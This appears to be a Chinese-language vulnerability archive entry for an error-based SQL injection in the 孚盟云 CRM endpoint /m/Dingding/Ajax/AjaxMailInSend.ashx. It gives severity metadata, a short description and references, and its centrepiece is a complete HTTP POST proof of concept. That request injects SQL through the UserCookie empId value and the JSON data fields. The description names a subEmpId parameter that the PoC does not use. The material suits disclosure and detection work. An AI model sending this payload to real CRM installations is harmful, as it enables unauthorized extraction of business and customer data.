---
title: 孚盟云 CRM /m/Dingding/Ajax/AjaxMailInSend.ashx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fumeng
biupoc_url: https://poc.biu.life/ti/Qr95gFBqQ6dH53DYzCKK6nytRS2AQ2ODKUK-xaYlI7MlXSsrPZTDpb_rLAlBAHAexGPcp6y9YGaT7NinopTmoh5zWY7ubWacCAfE7pUlAozEOO8BIKPi_g
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxMailInSend-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://www.ddpoc.com/DVB-2024-6003.html
- https://github.com/hackoadmin/POC2/blob/main/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MailAjax.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_48368964/article/details/142616458
---

# 孚盟云 CRM /m/Dingding/Ajax/AjaxMailInSend.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Qr95gFBqQ6dH53DYzCKK6nytRS2AQ2ODKUK-xaYlI7MlXSsrPZTDpb_rLAlBAHAexGPcp6y9YGaT7NinopTmoh5zWY7ubWacCAfE7pUlAozEOO8BIKPi_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

孚盟云CRM系统的/m/Dingding/Ajax/AjaxMailInSend.ashx接口在处理subEmpId参数时，未对用户输入的SQL语句进行有效过滤和校验，存在报错型SQL注入漏洞。攻击者可通过构造恶意的SQL注入语句，利用该漏洞非法获取数据库敏感信息，甚至执行任意SQL命令。

## PoC

```http
POST /m/Dingding/Ajax/AjaxMailInSend.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 69
Cookie: UserCookie={"empId":"' and 1/user--"}

action=getEmpAndImg&data={"name": "' 1>user--","emplId":"' 1>user--"}
```

独立文件：[`pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxmailinsend-ashx-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云-crm-m-dingding-ajax-ajaxmailinsend-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fumeng
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxMailInSend-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://www.ddpoc.com/DVB-2024-6003.html
- https://github.com/hackoadmin/POC2/blob/main/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MailAjax.ashx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_48368964/article/details/142616458
